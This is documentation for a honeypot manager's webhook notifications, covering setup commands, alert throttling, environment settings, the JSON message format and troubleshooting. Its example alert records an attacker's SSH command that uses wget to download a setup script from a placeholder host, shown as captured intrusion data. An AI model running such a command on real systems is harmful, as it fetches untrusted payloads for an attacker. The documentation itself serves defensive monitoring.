Notifications
=============

The manager can send its alerts to **Discord**, **Slack** or any endpoint that accepts JSON, and tell you when a sensor stops answering. Nothing is sent until you set a webhook.

Setup
-----

Create an incoming webhook in Discord or Slack and copy its URL, then run on the manager:

.. code-block:: text

   manager [3 active] > webhook set

   Webhook URL:
   Format: discord, slack or json [discord]:
   Lowest severity to send: low, medium, high or critical [high]:

The URL stays hidden while you paste it. The format is guessed from the URL. A test message is sent before anything is saved, so a wrong URL is noticed at once.

.. list-table::
   :header-rows: 1
   :widths: 25 75

   * - Command
     - Description
   * - ``webhook``
     - Show where the alerts go, from which severity, when the last message was sent and the last error
   * - ``webhook set``
     - Set or replace the webhook, after a test message
   * - ``webhook test``
     - Send a test message
   * - ``webhook off``
     - Stop sending notifications and forget the webhook

What Is Sent
------------

- **Alerts**: one message per rule and IP, with the severity, the number of events, the sensors, the last event and a link to the attacker's page. The same rule and IP then stay silent for 60 minutes. What happened in the meantime is counted in the next message.
- **Many alerts at once**: at most 10 messages per minute, the most severe first. The others are grouped into a single summary.
- **Sensors**: a message when a sensor is unreachable for two checks in a row, and another one when it is back.
- **After an outage**: what could not be sent is tried again every minute. Alerts of the last 24 hours are caught up, and those older than one hour are grouped into one message.

:ref:`Trusted addresses <trusted-ips>` raise no alert, so they are never notified. Passwords are never sent.

The text that comes from attackers (commands, usernames, paths) is shortened and neutralized: it cannot mention someone, add a link or change the layout of a message.

Settings
--------

``webhook set`` writes the first three values in ``manager/.env`` (mode 600). You can add the last two by hand. They apply from the next message, without a restart:

.. list-table::
   :header-rows: 1
   :widths: 32 23 45

   * - Variable
     - Default
     - Meaning
   * - ``WEBHOOK_URL``
     - none
     - Where the messages are sent
   * - ``WEBHOOK_FORMAT``
     - guessed from the URL
     - ``discord``, ``slack`` or ``json``
   * - ``WEBHOOK_SEVERITY``
     - ``high``
     - Lowest severity to send
   * - ``WEBHOOK_REPEAT_MINUTES``
     - ``60``
     - Pause before the same rule and IP are notified again (1–10080)
   * - ``DASHBOARD_URL``
     - ``https://<manager>``
     - Address used in the links. Set it when you reach the dashboard through another name or port

.. warning::

   Anyone who has the URL of a Discord or Slack webhook can post in the channel. Keep ``manager/.env`` private, and create a new webhook if the URL leaks.

JSON Format
-----------

With the ``json`` format, each message is a ``POST`` request with a JSON body. Any ``2xx`` answer within 10 seconds confirms the delivery. Redirects are not followed.

An alert:

.. code-block:: json

   {
     "source": "melissae",
     "type": "alert",
     "text": "Critical alert: Post-compromise SSH command from 203.0.113.45 (2 events)",
     "severity": "critical",
     "rule": {"id": "MLS009", "name": "Post-compromise SSH command"},
     "ip": "203.0.113.45",
     "sensors": ["edge-paris"],
     "protocol": "ssh",
     "events": 2,
     "first_event_at": "2026-12-22T19:51:35.120000Z",
     "last_event_at": "2026-12-22T19:51:37.582384Z",
     "last_event": {
       "command": "wget http://pool-cdn.example.net/x/setup.sh",
       "user": "deploy"
     },
     "url": "https://manager.example.com/attackers/203.0.113.45"
   }

The ``type`` says what the message is about. ``text`` is always a sentence that can be shown as is:

.. list-table::
   :header-rows: 1
   :widths: 25 75

   * - Type
     - Fields
   * - ``alert``
     - See above. ``last_event`` holds ``command`` or ``action``, then ``user`` and ``path`` when they exist
   * - ``summary``
     - Several alerts in one message: ``severity`` (the highest), ``events``, ``addresses``, ``first_event_at``, ``last_event_at`` and ``rules`` (``name``, ``events``). ``late`` is ``true`` for alerts older than one hour
   * - ``sensor_unreachable``
     - ``sensor`` and ``unreachable_since``
   * - ``sensor_back``
     - ``sensor``, ``unreachable_since`` and ``back_at``
   * - ``test``
     - Sent by ``webhook set`` and ``webhook test``

Your endpoint must accept requests without authentication, or carry a secret in its URL. Its TLS certificate must be trusted by the manager.

Troubleshooting
---------------

Run ``webhook`` on the manager: the last error is displayed there.

.. list-table::
   :header-rows: 1
   :widths: 42 58

   * - Error
     - Cause and fix
   * - ``the URL is wrong or the webhook was deleted``
     - Create a new webhook and run ``webhook set``
   * - ``the URL redirects elsewhere, use the final one``
     - Enter the address the redirect leads to
   * - ``its TLS certificate is not trusted``
     - The endpoint uses a self-signed or expired certificate. Add its CA to the system of the manager, or renew the certificate
   * - ``too many messages, will retry``
     - The service limits the rate. The messages are sent at the next run
   * - ``no answer within 10 seconds``, ``connection refused``, ``host not found``
     - The manager cannot reach the endpoint: check the address and the firewall
